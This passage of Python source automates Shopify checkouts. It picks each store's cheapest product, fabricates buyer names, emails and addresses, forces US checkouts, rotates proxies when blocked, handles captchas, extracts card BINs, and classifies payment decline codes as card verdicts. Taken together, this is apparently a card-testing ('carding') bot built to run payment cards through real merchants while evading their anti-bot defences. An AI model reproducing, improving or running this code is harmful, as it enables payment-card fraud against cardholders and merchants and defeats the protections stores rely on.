    "network is unreachable", "no route to host", "unreachable",
    "curl: (", "openssl", "getaddrinfo", "eof occurred",
)


def _looks_like_connection_error(text):
    if not text or not isinstance(text, str): return False
    t = text.lower()
    return any(p in t for p in _CONNECTION_ERROR_PATTERNS)


# ═══════════════════════════════════════════════════════════════════════
# URL normalizer
# ═══════════════════════════════════════════════════════════════════════
def normalize_and_extract(raw_url):
    if not raw_url:
        return None, None, None
    # Fix common protocol typos (ttps://, https//, etc.)
    raw_url = raw_url.strip()
    if raw_url.startswith("ttps://"):
        raw_url = "https://" + raw_url[7:]
    elif raw_url.startswith("https:/") and not raw_url.startswith("https://"):
        raw_url = "https://" + raw_url[8:]
    if not raw_url.startswith(("http://", "https://")):
        raw_url = "https://" + raw_url
    p = urlparse(raw_url)
    if not p.netloc:
        return None, None, None
    origin = f"{p.scheme}://{p.netloc}"

    variant_hint = None
    if p.query:
        try:
            from urllib.parse import parse_qs
            q = parse_qs(p.query)
            for k in ("id", "variant", "variant_id"):
                if q.get(k):
                    v = (q[k][0] or "").strip()
                    if v.isdigit():
                        variant_hint = v
                        break
        except Exception:
            pass

    product_hint = None
    m = re.search(r"/products/([^/?#]+)", p.path or "")
    if m:
        product_hint = m.group(1)

    return origin, variant_hint, product_hint


# ═══════════════════════════════════════════════════════════════════════
# Parsing helpers
# ═══════════════════════════════════════════════════════════════════════
def extract_between(text, start, end):
    if not text or not start or not end: return None
    try:
        if start in text:
            parts = text.split(start, 1)
            if len(parts) > 1 and end in parts[1]:
                r = parts[1].split(end, 1)[0]
                return r if r else None
        return None
    except Exception:
        return None


def extract_merch_stable_id(delivery_line):
    if not isinstance(delivery_line, dict): return None
    tm = delivery_line.get("targetMerchandise")
    if isinstance(tm, dict):
        for key in ("linesV2", "lines"):
            lines = tm.get(key)
            if isinstance(lines, list) and lines and isinstance(lines[0], dict):
                sid = lines[0].get("stableId")
                if sid: return sid
    tml = delivery_line.get("targetMerchandiseLines")
    if isinstance(tml, dict):
        lines = tml.get("lines")
        if isinstance(lines, list) and lines and isinstance(lines[0], dict):
            sid = lines[0].get("stableId")
            if sid: return sid
    return delivery_line.get("stableId")


def extract_selected_strategy_handle(dl):
    if not isinstance(dl, dict): return None
    sel = dl.get("selectedDeliveryStrategy")
    if isinstance(sel, dict) and sel.get("handle"): return sel["handle"]
    return None


def _strategy_amount(s):
    """Shipping price (float) for a delivery strategy, or None."""
    try:
        a = s.get("amount") or {}
        v = (a.get("value") or {}).get("amount")
        if v is not None:
            return float(str(v))
    except (TypeError, ValueError):
        pass
    return None


def extract_available_strategy_handle(dl):
    """Pick the CHEAPEST available delivery strategy (lowest shipping amount).

    Shopify lists multiple strategies (e.g. Standard $0 / Expedited $6.90);
    picking the first could be the expensive one. Choose min(amount)."""
    if not isinstance(dl, dict): return None
    strategies = dl.get("availableDeliveryStrategies")
    if not isinstance(strategies, list): return None
    candidates = [s for s in strategies if isinstance(s, dict) and s.get("handle")]
    if not candidates: return None
    with_price = [(s, _strategy_amount(s)) for s in candidates]
    priced = [(s, p) for s, p in with_price if p is not None]
    if priced:
        best = min(priced, key=lambda x: x[1])[0]
        amts = ", ".join(f"{p}" for _, p in priced)
        print(f"[delivery] cheapest of {len(priced)} strategies ({amts}) -> {str(best.get(chr(104)+'andle'))[:16]}")
        return best["handle"]
    return candidates[0]["handle"]


def resolve_delivery_strategy(dl):
    # Prefer the CHEAPEST available strategy (lowest shipping). Fall back to
    # Shopify's already-selected one only when no priced strategy is present.
    h = extract_available_strategy_handle(dl)
    if h: return h, "cheapest"
    h = extract_selected_strategy_handle(dl)
    if h: return h, "selected"
    return None, None


def extract_requires_shipping(dl):
    if not isinstance(dl, dict): return None
    tm = dl.get("targetMerchandise")
    if isinstance(tm, dict):
        lines = tm.get("linesV2") or tm.get("lines") or []
        if lines and isinstance(lines[0], dict):
            merch = lines[0].get("merchandise") or {}
            if "requiresShipping" in merch:
                return bool(merch["requiresShipping"])
    return None


def extract_captcha_challenge(sp):
    if not isinstance(sp, dict): return None
    cap = sp.get("captcha") or {}
    tn = cap.get("__typename")
    if tn == "Captcha":
        return cap.get("provider"), cap.get("sitekey"), cap.get("token")
    if tn == "PendingTerms":
        return "PENDING", None, cap.get("taskId")
    return None



async def fetch_store_country(session, domain, proxy=None, profile=None):
    """Store's home country from /meta.json. Tries the given domain, the
    .myshopify.com origin, and retries — /meta.json is tiny and usually
    reachable even when product APIs rate-limit."""
    h = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
         "Accept": "application/json,text/plain,*/*"}
    doms = [domain]
    try:
        host = urlparse(domain).netloc
        if host and ".myshopify.com" not in host:
            doms.append(f"https://{host.split('.')[0]}.myshopify.com")
    except Exception:
        pass
    for _try in range(2):
        for d in doms:
            try:
                r = await session.get(f"{d}/meta.json", headers=h, proxy=proxy, timeout=10)
                if r.status_code == 200:
                    j = r.json() or {}
                    cc = (j.get("country") or "").upper()
                    if len(cc) == 2:
                        return cc, (j.get("ships_to_countries") or [])
            except Exception as _fe:
                print(f"[store-country] meta err {d}: {str(_fe)[:60]}")
                continue
        await asyncio.sleep(0.4)
    return None, []


def _currency_for_country(iso):
    for cur, c in C2C.items():
        if c == iso: return cur
    return "USD"


def _positive_amount(val):
    if val is None: return None
    try:
        return str(val) if float(str(val)) > 0 else None
    except (TypeError, ValueError):
        return None


def _cc_digits(cc):
    return re.sub(r"\D", "", str(cc))


def _cc_bin(cc):
    digits = _cc_digits(cc)
    return digits[:8] if len(digits) >= 8 else None


def _safe_poll_seconds(val, default=2.0):
    try:
        f = float(val)
        return f if f > 0 else default
    except (TypeError, ValueError):
        return default


def _gen_attempt_token(source_id):
    alphabet = string.ascii_lowercase + string.digits
    return f"{source_id}-{''.join(secrets.choice(alphabet) for _ in range(11))}"


def _gen_page_id():
    h = uuid.uuid4().hex
    return (f"{h[:8].lower()}-{h[8:12].upper()}-{h[12:16].upper()}"
            f"-{h[16:20].upper()}-{h[20:].upper()}")


def _payment_referer(checkout_url, source_id=None):
    if not checkout_url: return checkout_url
    if "/payment" in checkout_url: return checkout_url
    parts = checkout_url.split("?", 1)
    base = parts[0].rstrip("/")
    qs = "?" + parts[1] if len(parts) == 2 else ""
    m = re.match(r"^(.*?/checkouts/cn/[^/]+/[a-z]{2}-[a-z]{2})$", base)
    if m: return m.group(1) + "/payment" + qs
    m = re.match(r"^(.*?/checkouts/cn/[^/]+)$", base)
    if m: return m.group(1) + "/en-us/payment" + qs
    m = re.match(r"^(.*?/checkouts/[^/]+)$", base)
    if m: return m.group(1) + "/payment" + qs
    return checkout_url


def _billing_street_dict(street, address2, city, country_code, s_zip,
                         firstName, lastName, state, phone):
    return {
        "address1": street, "address2": address2 or "",
        "city": city, "countryCode": country_code, "postalCode": s_zip,
        "firstName": firstName, "lastName": lastName, "zoneCode": state,
        "phone": phone or "",
    }


def _payment_method_wrapper(direct_payment_method):
    return {
        "directPaymentMethod": direct_payment_method,
        "giftCardPaymentMethod": None, "ownedGiftCardPaymentMethod": None,
        "redeemablePaymentMethod": None, "walletPaymentMethod": None,
        "walletsPlatformPaymentMethod": None, "localPaymentMethod": None,
        "paymentOnDeliveryMethod": None, "paymentOnDeliveryMethod2": None,
        "manualPaymentMethod": None, "customPaymentMethod": None,
        "offsitePaymentMethod": None, "customOnsitePaymentMethod": None,
        "deferredPaymentMethod": None, "customerCreditCardPaymentMethod": None,
        "paypalBillingAgreementPaymentMethod": None, "remotePaymentInstrument": None,
    }


def _money(amount_str, currency):
    return {"value": {"amount": str(amount_str), "currencyCode": currency}}


def _delivery_target(stable_id):
    if stable_id:
        return {"lines": [{"stableId": stable_id}]}
    return {"any": True}


def _delivery_none_line(stable_id):
    return {
        "selectedDeliveryStrategy": {
            "deliveryStrategyMatchingConditions": {
                "estimatedTimeInTransit": {"any": True},
                "shipments": {"any": True}},
            "options": {}},
        "targetMerchandiseLines": _delivery_target(stable_id),
        "deliveryMethodTypes": ["NONE"],
        "expectedTotalPrice": {"any": True},
        "destinationChanged": True,
    }


def _delivery_shipping_line(stable_id, strategy_handle, billing_street):
    return {
        "destination": {"streetAddress": dict(billing_street)},
        "selectedDeliveryStrategy": {
            "deliveryStrategyByHandle": {
                "handle": strategy_handle, "customDeliveryRate": False},
            "options": {}},
        "targetMerchandiseLines": _delivery_target(stable_id),
        "deliveryMethodTypes": ["SHIPPING"],
        "expectedTotalPrice": {"any": True},
        "destinationChanged": True,
    }


def _initial_shipping_line(billing_street, stable_id):
    return {
        "destination": {"partialStreetAddress": {
            "address1": billing_street["address1"], "address2": billing_street["address2"],
            "city": billing_street["city"], "countryCode": billing_street["countryCode"],
            "postalCode": billing_street["postalCode"],
            "firstName": billing_street["firstName"], "lastName": billing_street["lastName"],
            "zoneCode": billing_street["zoneCode"], "phone": billing_street["phone"]}},
        "selectedDeliveryStrategy": {
            "deliveryStrategyMatchingConditions": {
                "estimatedTimeInTransit": {"any": True},
                "shipments": {"any": True}},
            "options": {}},
        "targetMerchandiseLines": _delivery_target(stable_id),
        "deliveryMethodTypes": ["SHIPPING"],
        "expectedTotalPrice": {"any": True},
        "destinationChanged": True,
    }


def extract_clean_response(message):
    if not message: return "UNKNOWN_ERROR"
    message = str(message)
    BLOCK = {"skip_shop_pay", "auto_redirect", "edge_redirect",
             "locale", "true", "false", "null", "undefined"}
    if message.lower().strip() in BLOCK: return "UNKNOWN_ERROR"
    message = re.sub(r"<[^>]+>", "", message).strip()
    for pat in (r"(PAYMENTS_[A-Z_]+)", r"(CARD_[A-Z_]+)", r"(MERCHANDISE_[A-Z_]+)",
                r"(DELIVERY_[A-Z_]+)", r"(TOTAL_[A-Z_]+)", r"(TAX_[A-Z_]+)",
                r"([A-Z]+_[A-Z]+_[A-Z_]+)", r"([A-Z]+_[A-Z_]+)",
                r'\{"code":"([^"]+)"'):
        for m in re.findall(pat, message, re.IGNORECASE):
            if isinstance(m, tuple): m = m[0]
            if m and "_" in m and len(m) < 80:
                clean = m.strip("{}:'\" ")
                if clean.lower() not in BLOCK: return clean
    return message[:120]


def extract_real_error_from_text(text):
    if not text: return None
    try:
        parsed = json.loads(text)
        errs = parsed.get("errors")
        if errs:
            # Handle string error (e.g. {"errors":"Parameter Missing or Invalid"})
            if isinstance(errs, str):
                return errs
            # Handle list of dicts
            if isinstance(errs, list):
                first = errs[0] if errs else None
                if isinstance(first, dict):
                    code = (first.get("extensions", {}) or {}).get("code") or first.get("code", "")
                    msg = first.get("message", "")
                    if isinstance(msg, dict): msg = json.dumps(msg)
                    if code and msg: return f"{code}: {msg}"
                    if code: return code
                    if msg: return msg
                if first is not None and not isinstance(first, dict):
                    # errors list contains non-dict items (strings, etc.)
                    return str(first)
        submit_data = parsed.get("data", {}).get("submitForCompletion", {})
        if submit_data:
            rtype = submit_data.get("__typename", "")
            if rtype == "SubmitRejected":
                errs = submit_data.get("errors", [])
                if errs:
                    e = errs[0]
                    code = e.get("code", "")
                    msg = (e.get("localizedMessage")
                           or e.get("nonLocalizedMessage") or e.get("message", ""))
                    if isinstance(msg, dict): msg = json.dumps(msg)
                    if code and msg: return f"{code}: {msg}"
                    if code: return code
                    if msg: return msg
            if rtype == "SubmitFailed":
                reason = submit_data.get("reason", "")
                if reason: return str(reason)
    except Exception:
        pass
    return None


class Utils:
    @staticmethod
    def get_random_name():
        firsts = ["James","John","Robert","Michael","William","David",
                  "Mary","Patricia","Jennifer","Linda","Thomas","Charles"]
        lasts  = ["Smith","Johnson","Williams","Brown","Jones","Garcia",
                  "Miller","Davis","Rodriguez","Wilson"]
        return random.choice(firsts), random.choice(lasts)
    @staticmethod
    def generate_email(first, last):
        domains = ["gmail.com","yahoo.com","outlook.com","hotmail.com"]
        return f"{first.lower()}{last.lower()}{random.randint(10,9999)}@{random.choice(domains)}"


def pick_addr(currency):
    currency = (currency or "USD").upper()
    cc = C2C.get(currency)
    if cc and cc in book and cc in SHOPIFY_PAYMENTS_COUNTRIES:
        e = random.choice(book[cc]).copy()
        e["countryCode"] = cc
        print(f"[address] 🎯 picked {cc} (currency={currency})")
        return e
    if cc == "US":
        e = _gen_us_addr()
        print(f"[address] 🎯 picked US (currency={currency})")
        return e
    # Currency has an address book but its country isn't a Shopify-Payments
    # country (e.g. INR -> IN). Still MATCH the presentment currency by using
    # the geo-correct address; otherwise the buyer identity mismatches.
    if cc and cc in book:
        e = random.choice(book[cc]).copy()
        e["countryCode"] = cc
        print(f"[address] 🎯 picked {cc} (currency={currency}, non-gateway)")
        return e
    for cur, c in C2C.items():
        if cur == currency and c in book and c in SHOPIFY_PAYMENTS_COUNTRIES:
            e = random.choice(book[c]).copy()
            e["countryCode"] = c
            print(f"[address] 🎯 picked {c} (currency={currency})")
            return e
    e = _gen_us_addr()
    print(f"[address] 🎯 picked US (default)")
    return e


# ═══════════════════════════════════════════════════════════════════════
# Store discovery
# ═══════════════════════════════════════════════════════════════════════
async def fetch_primary_domain(session, url, headers, proxy):
    try:
        r = await session.post(f"{url}/api/2024-01/graphql.json",
                               json={"query": "{ shop { primaryDomain { url } } }"},
                               headers=headers, proxy=proxy, timeout=8)
        if r.status_code == 200:
            pd = (r.json().get("data", {}) or {}).get("shop", {}) \
                   .get("primaryDomain", {}).get("url")
            if pd: return pd.rstrip("/")
    except Exception:
        pass
    return None

async def verify_shopify_store(session, ourl, proxy, profile):
    """Checks if the site is actually a Shopify store by hitting /meta.json"""
    try:
        h = _probe_headers(profile, ourl)
        r = await session.get(f"{ourl}/meta.json", headers=h, proxy=proxy, timeout=8)
        if r.status_code == 200:
            try:
                data = r.json()
                if "shop" in data or "currency" in data:
                    return True
            except ValueError:
                pass
        
        # Fallback: Check if /cart.js exists and returns standard Shopify keys
        r2 = await session.get(f"{ourl}/cart.js", headers=h, proxy=proxy, timeout=8)
        if r2.status_code == 200:
            try:
                data = r2.json()
                if "items" in data and "currency" in data:
                    return True
            except ValueError:
                pass
                
    except Exception:
        pass
    return False

async def detect_currency_via_meta(session, domain, proxy, profile):
    try:
        r = await session.get(f"{domain}/meta.json",
                              headers=_probe_headers(profile, domain),
                              proxy=proxy, timeout=5)
        if r.status_code == 200:
            c = r.json().get("currency")
            if c: return c.upper()
    except Exception: pass
    return None


async def detect_currency_via_cartjs(session, domain, proxy, profile):
    try:
        r = await session.get(f"{domain}/cart.js",
                              headers=_probe_headers(profile, domain),
                              proxy=proxy, timeout=5)
        if r.status_code == 200:
            c = r.json().get("currency")
            if c: return c.upper()
    except Exception: pass
    return None


async def detect_store_currency(session, domain, proxy, profile):
    # meta.json reports the shop's PRIMARY currency; cart.js reflects the
    # buyer's GEO session and can disagree (e.g. meta=USD / cart=INR from
    # a datacenter IP). Prefer meta.json, fall back to cart.js.
    for detector in (detect_currency_via_meta, detect_currency_via_cartjs):
        try:
            r = await detector(session, domain, proxy, profile)
            if isinstance(r, str) and r:
                return r
        except Exception:
            continue
    return "USD"


async def probe_cart_requires_shipping(session, domain, proxy, profile):
    try:
        r = await session.get(f"{domain}/cart.js",
                              headers=_probe_headers(profile, domain),
                              proxy=proxy, timeout=5)
        if r.status_code == 200:
            j = r.json() or {}
            items = j.get("items") or []
            if items:
                return any(bool(it.get("requires_shipping", True)) for it in items)
    except Exception:
        pass
    return True


async def fetch_cheapest_candidate(session, domain, profile, proxy, exclude_vids=None):
    endpoints = [
        f"{domain}/products.json",
        f"{domain}/collections/all/products.json",
    ]
    MAX_PAGES = int(os.environ.get("MAX_PRODUCT_PAGES", "20"))
    for base_url in endpoints:
        best, best_price = None, float("inf")
        for page in range(1, MAX_PAGES + 1):
            try:
                r = await session.get(base_url,
                                      params={"limit": 250, "page": page},
                                      headers=_probe_headers(profile, domain),
                                      proxy=proxy, timeout=15)
            except Exception as e:
                print(f"[candidates] request error {base_url}: {str(e)[:100]}")
                break
            if r.status_code in (400, 403, 404):
                print(f"[candidates] {base_url} → {r.status_code} (trying next endpoint)")
                break
            if r.status_code != 200:
                print(f"[candidates] {base_url} HTTP {r.status_code}")
                break
            try:
                items = (r.json() or {}).get("products", [])
            except Exception:
                break
            if not items:
                break
            for prod in items:
                handle = prod.get("handle", "")
                for v in prod.get("variants", []):
                    if not v.get("available"):
                        continue
                    try:
                        price = float(v.get("price", "0"))
                    except (ValueError, TypeError):
                        continue
                    if price < MIN_PRICE or price >= best_price:
                        continue
                    if not v.get("requires_shipping", True):
                        continue
                    if exclude_vids and str(v.get("id", "")) in exclude_vids:
                        continue
                    best_price = price
                    best = {
                        "variant_id": str(v.get("id", "")),
                        "price": f"{price:.2f}",
                        "handle": handle,
                        "requires_shipping": v.get("requires_shipping", True),
                    }
            if best:
                print(f"[candidates] ✅ cheapest {best['variant_id']} @ {best['price']} (via {base_url})")
                return best
    return None


# ═══════════════════════════════════════════════════════════════════════
# Storefront cart
# ═══════════════════════════════════════════════════════════════════════
async def storefront_cart_add(session, domain, numeric_variant_id, quantity,
                              referer, proxy, profile):
    h = build_headers(profile, domain, for_document=False)
    h["content-type"] = "application/x-www-form-urlencoded; charset=UTF-8"
    h["accept"] = "application/json, text/javascript, */*; q=0.01"
    h["x-requested-with"] = "XMLHttpRequest"
    h["referer"] = referer or f"{domain}/"
    r = None
    _last_err = None
    for _ctry in range(3):
        try:
            r = await session.post(f"{domain}/cart/add.js",
                                   data={"id": str(numeric_variant_id), "quantity": str(quantity),
                                         "form_type": "product", "utf8": "✓"},
                                   headers=h, proxy=proxy, timeout=15)
            break
        except Exception as e:
            _last_err = e
            print(f"[cart] ❌ try{_ctry+1} {str(e)[:120]}")
            if _ctry < 2:
                await asyncio.sleep(0.5 + _ctry * 0.5)
    if r is None:
        return False, "Change Proxy"
    if r.status_code == 422:
        try:
            err = r.json() or {}
            msg = (err.get("description") or err.get("message") or "unavailable")[:80]
        except Exception:
            msg = "unavailable"
        _low = str(msg).lower()
        # "Your cart is not valid" almost always means the proxy's stale/geo
        # session cookie no longer matches the store's cart → a FRESH IP + new
        # session resolves it. Also covers throttle-y 422s. Rotate, don't fail.
        if "not valid" in _low or "invalid" in _low or "unavailable" in _low:
            return False, "Change Proxy"
        return False, f"Cart: {msg}"
    if r.status_code != 200:
        # 429/5xx/block = IP throttled, not a card verdict → rotate proxy.
        # 423 = Shopify "Locked" (bot/lock on this IP) → rotate too.
        if looks_like_block_or_throttle(r.text) or r.status_code in (423, 429, 430, 500, 502, 503, 520, 521, 522, 523, 524):
            return False, "Change Proxy"
        return False, f"Cart failed: {r.status_code}"
    try:
        j = r.json() or {}
    except Exception:
        if looks_like_block_or_throttle(r.text):
            return False, "Change Proxy"
        return False, "Cart failed: bad JSON"

    target_vid = str(numeric_variant_id)
    if isinstance(j, dict) and isinstance(j.get("items"), list) and j["items"]:
        item = next((it for it in j["items"] if str(it.get("variant_id")) == target_vid), j["items"][0])
    elif isinstance(j, dict) and (j.get("variant_id") or j.get("id")):
        item = j
    else:
        return False, "Cart failed: no items"

    raw_price = item.get("final_price") or item.get("price") or 0
    try:
        price_str = (f"{float(raw_price):.2f}" if isinstance(raw_price, str) and "." in raw_price
                     else f"{float(raw_price) / 100:.2f}")
    except (ValueError, TypeError):
        price_str = "0.00"

    return True, {"variant_id": str(item.get("variant_id") or numeric_variant_id),
                  "price": price_str,
                  "requires_shipping": bool(item.get("requires_shipping", True))}


async def view_cart_page(session, domain, referer, proxy, profile):
    h = build_headers(profile, domain, for_document=True, sec_fetch_site="same-origin", with_user=True)
    h["referer"] = referer or f"{domain}/"
    try:
        r = await session.get(f"{domain}/cart", headers=h, proxy=proxy,
                              timeout=15, allow_redirects=True)
        if r.status_code == 200: return r.text
    except Exception: pass
    return ""


async def resolve_checkout_after_cart(session, domain, cart_html, proxy, profile, country=None):
    # ── FORCE US CHECKOUT (like Rukia) ──
    # Shipping to the US is free/cheap on nearly every store; a non-US checkout
    # (e.g. en-sg via proxy geo) charges $20-60 intl shipping which inflates the
    # total and trips the amount CAPTCHA. `?country=US` opens an en-us checkout
    # (USD, free US shipping) regardless of the proxy's location.
    if os.environ.get("FORCE_US", "1") not in ("0", "false", "no"):
        try:
            us_h = build_headers(profile, domain, for_document=True,
                                 sec_fetch_site="same-origin", with_user=True)
            us_h["referer"] = f"{domain}/cart"
            _carg = (country or "US").upper()
            _cpath = f"{domain}/checkout" + (f"?country={_carg}" if len(_carg) == 2 else "")
            r_us = await session.get(_cpath,
                                     headers=us_h, proxy=proxy, timeout=20,
                                     allow_redirects=True)
            if "/checkouts/" in str(r_us.url):
                print(f"[checkout] 🗽 forced US checkout -> {str(r_us.url)[:70]}")
                return str(r_us.url), r_us.text, r_us
            if "authentication" in str(r_us.url) or "oauth" in str(r_us.url):
                return "AUTH_REQUIRED", "", r_us
        except Exception as _us_e:
            print(f"[checkout] US force failed: {str(_us_e)[:60]}")

    post_h = _checkout_headers(profile, domain, domain)
    post_h["referer"] = f"{domain}/cart"
    post_h["content-type"] = "application/x-www-form-urlencoded"

    data = {"checkout": ""}
    tok = extract_between(cart_html or "", 'name="authenticity_token" value="', '"')
    if tok: data["authenticity_token"] = tok
    try:
        r = await session.post(f"{domain}/cart", data=data, headers=post_h,
                               proxy=proxy, timeout=15, allow_redirects=False)
        loc = r.headers.get("Location") or r.headers.get("location")
        if loc:
            full = loc if loc.startswith("http") else f"{domain}{loc}"
            try:
                redir_h = build_headers(profile, domain, for_document=True,
                                        sec_fetch_site="same-origin", with_user=False)
                redir_h["referer"] = f"{domain}/cart"
                r2 = await session.get(full, headers=redir_h, proxy=proxy,
                                       timeout=20, allow_redirects=True)
                if "/checkouts/" in str(r2.url):
                    return str(r2.url), r2.text, r2
                if "authentication" in str(r2.url) or "oauth" in str(r2.url):
                    return "AUTH_REQUIRED", "", r2
            except Exception: pass
    except Exception: pass

    try:
        direct_h = build_headers(profile, domain, for_document=True, sec_fetch_site="same-origin", with_user=True)
        direct_h["referer"] = f"{domain}/cart"
        r = await session.get(f"{domain}/checkout", headers=direct_h,
                              proxy=proxy, timeout=20, allow_redirects=True)
        if "/checkouts/" in str(r.url):
            return str(r.url), r.text, r
        if "authentication" in str(r.url) or "oauth" in str(r.url):
            return "AUTH_REQUIRED", "", r
    except Exception: pass

    # Fallback: cart permalink + explicit checkout flag (works when the
    # POST /cart redirect is WAF-blocked but cart cookies are valid).
    for _path in (f"{domain}/cart?checkout=1", f"{domain}/checkout?checkout=1"):
        try:
            pm_h = build_headers(profile, domain, for_document=True, sec_fetch_site="same-origin", with_user=True)
            pm_h["referer"] = f"{domain}/cart"
            r = await session.get(_path, headers=pm_h, proxy=proxy,
                                  timeout=20, allow_redirects=True)
            if "/checkouts/" in str(r.url):
                return str(r.url), r.text, r
            if "authentication" in str(r.url) or "oauth" in str(r.url):
                return "AUTH_REQUIRED", "", r
        except Exception:
            continue
    return None, None, None


# ═══════════════════════════════════════════════════════════════════════
# Persisted ID discovery
# ═══════════════════════════════════════════════════════════════════════
async def discover_persisted_ids(session, checkout_html, checkout_origin,
                                 headers, proxy, profile):
    OPS = ("Proposal", "SubmitForCompletion", "PollForReceipt")
    ids = {}
    for manifest_url in (f"https://{checkout_origin}/checkouts/internal/graphql/manifest",
                         f"https://{checkout_origin}/checkout-web/assets/manifest.json"):
        try:
            r = await session.get(manifest_url, headers=headers, proxy=proxy, timeout=8)
            if r.status_code == 200:
                for op in OPS:
                    m = re.search(rf'"{op}"\s*:\s*"([a-f0-9]{{64}})"', r.text)
                    if m: ids[op] = m.group(1)
                if len(ids) == len(OPS): return ids
        except Exception: pass

    js_urls = []
    js_urls += re.findall(r'src="(https?://[^"]+\.(?:js|mjs)[^"]*)"', checkout_html)
    for rel in re.findall(r'src="(/[^"]+\.(?:js|mjs)[^"]*)"', checkout_html):
        js_urls.append(f"https://{checkout_origin}{rel}")
    js_urls += re.findall(r'href="(https?://[^"]+\.(?:js|mjs)[^"]*)"', checkout_html)
    js_urls = list(dict.fromkeys(js_urls))[:30]
    if not js_urls: return ids

    def _patterns(op):
        return [
            rf'"{op}"\s*:\s*"([a-f0-9]{{64}})"',
            rf"'{op}'\s*:\s*'([a-f0-9]{{64}})'",
            rf'\.{op}\s*=\s*"([a-f0-9]{{64}})"',
            rf"\b{op}\s*=\s*([a-f0-9]{{64}})",
            rf'"{op}"\s*,\s*"([a-f0-9]{{64}})"',
            rf'\[\s*"{op}"\s*,\s*"([a-f0-9]{{64}})"',
        ]

    script_h = _script_headers(profile, checkout_origin)
    for url in js_urls:
        try:
            r = await session.get(url, proxy=proxy, timeout=12, headers=script_h)
            if r.status_code != 200: continue
            cl = r.headers.get("content-length")
            if cl and int(cl) > 3_000_000: continue
            text = r.text
            for op in OPS:
                if op in ids: continue
                for pat in _patterns(op):
                    m = re.search(pat, text)
                    if m: ids[op] = m.group(1); break
            if len(ids) == len(OPS): break
        except Exception: continue
    return ids


async def get_ids_for_build(build_id, session, checkout_html, checkout_origin,
                            headers, proxy, profile):
    if build_id and build_id in _ID_CACHE:
        return _ID_CACHE.get(build_id)
    ids = await discover_persisted_ids(session, checkout_html, checkout_origin,
                                       headers, proxy, profile)
    if ids and build_id:
        _ID_CACHE[build_id] = ids
    return ids


async def _raw_http_call(session, url, params, headers, json_data, proxy, retries=0):
    last_resp, last_text = None, ""
    for attempt in range(retries + 1):
        try:
            r = await session.post(url, params=params, headers=headers,
                                   json=json_data, proxy=proxy)
            text = r.text
            stripped = text.strip()
            is_5xx  = r.status_code in (502, 503, 504)
            is_html = stripped.startswith("<!DOCTYPE") or stripped.startswith("<html")

            if attempt < retries and is_5xx:
                wait = _throttle_wait(r, 0.5)
                print(f"[retry] {r.status_code} — retrying in {wait:.2f}s ({attempt+1}/{retries})")
                await asyncio.sleep(wait)
                last_resp, last_text = r, text
                continue

            if is_html:
                print(f"[raw] ⚠️ HTML status={r.status_code} head={stripped[:120]!r}")
                return r, "Change Proxy"

            return r, text
        except Exception as e:
            err = str(e)
            print(f"[raw] ⚠️ network exception: {err[:150]}")
            return None, "Change Proxy"
    return last_resp, last_text


def _strip_none_vars(variables):
    if not isinstance(variables, dict): return variables
    return {k: v for k, v in variables.items() if v is not None}


async def gql(session, op_name, headers, payload, proxy,
              checkout_html=None, checkout_origin=None, build_id=None,
              profile=None):
    retries = GQL_RETRY_ATTEMPTS if op_name in ("Proposal", "PollForReceipt") else 0
    current_id = _current_id_for(op_name)
    last_resp, last_text = None, ""
    clean_vars = _strip_none_vars(payload.get("variables", {}))

    if current_id and checkout_origin:
        url = f"https://{checkout_origin}/checkouts/internal/graphql/persisted"
        last_resp, last_text = await _raw_http_call(
            session, url, {"operationName": op_name}, headers,
            {**payload, "variables": clean_vars, "id": current_id},
            proxy, retries=retries)
        if not _is_persisted_stale(last_text):
            return last_resp, last_text
        print(f"[persisted] {op_name} — ID stale ({current_id[:12]}…)")

    if checkout_html and checkout_origin and profile:
        fresh_ids = await get_ids_for_build(
            build_id, session, checkout_html, checkout_origin,
            headers, proxy, profile)
        if fresh_ids.get(op_name):
            new_id = fresh_ids[op_name]
            if new_id != current_id:
                _set_persisted_id(op_name, new_id)
                url = f"https://{checkout_origin}/checkouts/internal/graphql/persisted"
                last_resp, last_text = await _raw_http_call(
                    session, url, {"operationName": op_name}, headers,
                    {**payload, "variables": clean_vars, "id": new_id},
                    proxy, retries=retries)
                if not _is_persisted_stale(last_text):
                    print(f"[persisted] {op_name} — recovered ({new_id[:12]}…)")
                    return last_resp, last_text

    if _RAW_QUERIES_AVAILABLE and checkout_origin and op_name in _RAW_QUERIES:
        raw_q = _RAW_QUERIES[op_name]
        if raw_q:
            url = f"https://{checkout_origin}/checkouts/unstable/graphql"
            print(f"[raw-tier3] {op_name} — falling back to raw query")
            last_resp, last_text = await _raw_http_call(
                session, url, {"operationName": op_name}, headers,
                {"query": raw_q, "variables": clean_vars, "operationName": op_name},
                proxy, retries=retries)
            if last_text and last_text != "Change Proxy":
                return last_resp, last_text

    if not last_text:
        return last_resp, "Change Proxy"
    return last_resp, last_text


def _extract_amounts_from_seller(sp):
    """Extract only: totals (for reporting) + payment identifiers.
    Tax / merch / shipping are intentionally NOT extracted — the submit
    payload uses {any: True} for those so Shopify computes them from
    the payment amount, eliminating TAX_TAX_INCLUSIVITY_MISMATCH on
    VAT-inclusive (UK/EU) stores."""
    out = {
        "checkout_total": None, "total": None, "running": None,
        "payment_identifier": None, "payment_stable_id": None,
        "payment_due_at": None, "payment_special": None,
        "gateway": None, "flexibility_terms": None,
    }
    try:
        v = (sp.get("checkoutTotal") or {}).get("value", {}).get("amount")
        if v is not None: out["checkout_total"] = str(v)
        v = (sp.get("total") or {}).get("value", {}).get("amount")
        if v is not None: out["total"] = str(v)
        v = (sp.get("runningTotal") or {}).get("value", {}).get("amount")
        if v is not None: out["running"] = str(v)
    except Exception: pass
    try:
        pay = sp.get("payment") or {}
        if pay.get("__typename") == "FilledPaymentTerms":
            best = None
            for m in pay.get("availablePaymentLines", []):
                pm = m.get("paymentMethod", {})
                ident = pm.get("paymentMethodIdentifier")
                if not ident: continue
                # Skip flexible/BNPL methods (installments, Klarna-style) — they
                # need a payment-flexibility template id we don't send and cause
                # PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH. Prefer plain
                # credit-card hosted-fields.
                _flex = bool(pm.get("paymentFlexibilityPaymentTermsTemplate")
                             or pm.get("paymentFlexibility")
                             or (pm.get("flexibility") or {})
                             or "installment" in str(pm.get("name", "")).lower()
                             or "klarna" in str(pm.get("name", "")).lower()
                             or "afterpay" in str(pm.get("name", "")).lower())
                if _flex:
                    continue
                if pm.get("checkoutHostedFields"):
                    best = pm; break
                if best is None: best = pm
            if best:
                out["payment_identifier"] = best["paymentMethodIdentifier"]
